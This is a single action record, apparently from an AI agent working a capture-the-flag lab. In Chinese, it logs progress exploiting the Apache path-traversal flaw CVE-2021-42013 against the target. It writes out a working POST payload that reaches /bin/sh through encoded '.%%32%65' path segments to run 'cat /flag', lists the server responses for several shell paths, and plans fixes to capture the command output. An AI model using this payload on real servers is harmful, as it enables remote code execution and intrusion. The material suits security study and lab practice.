# Action Call Record

## Action

- Name: output_evidence
- Human Readable Thought: 

## Params

```json
{"@action":"output_evidence","evidence":"## CVE-2021-42013 POST RCE 关键突破\n\n主体: POST /cgi-bin/.%%32%65/.%%32%65/.%%32%65/.%%32%65/bin/sh (body: echo;cat /flag)\n动作: 原始Socket发送标准CVE-2021-42013 POST RCE payload，Content-Type: application/x-www-form-urlencoded\n观测: 服务器返回 HTTP/1.1 200 OK + Transfer-Encoding: chunked + body \"0\\r\\n\\r\\n\"（空chunk），与之前GET请求返回404形成鲜明对比\n控制含义: POST方法成功触发路径穿越且/bin/sh被执行，但命令输出未回显到响应体；可能原因：(1)shell读取stdin而非QUERY_STRING/body，(2)输出被缓冲未flush，(3)需要特定Content-Type或body格式。同时/bin/bash和/bin/dash也返回200 chunked，/usr/bin/env返回500。\n\n## 替代Shell路径测试结果\n- /bin/sh -\u003e 200 chunked (执行成功但无输出)\n- /bin/bash -\u003e 200 chunked (同上)\n- /bin/dash -\u003e 200 chunked (同上)\n- /usr/bin/env -\u003e 500 Internal Server Error\n- GET /bin/sh?echo;cat+/flag -\u003e 500 (GET方式仍失败)","identifier":"cve42013_post_rce_200_chunked","next_movements":[{"id":"exploit_path_traversal_rce","op":"done"},{"content":"解决POST RCE 200但无输出的问题：尝试echo命令直接输出、调整body格式(echo;cat /flag改为cat /flag)、测试不同Content-Type及stdin传递方式","id":"post_rce_output_capture","op":"add"}]}
```

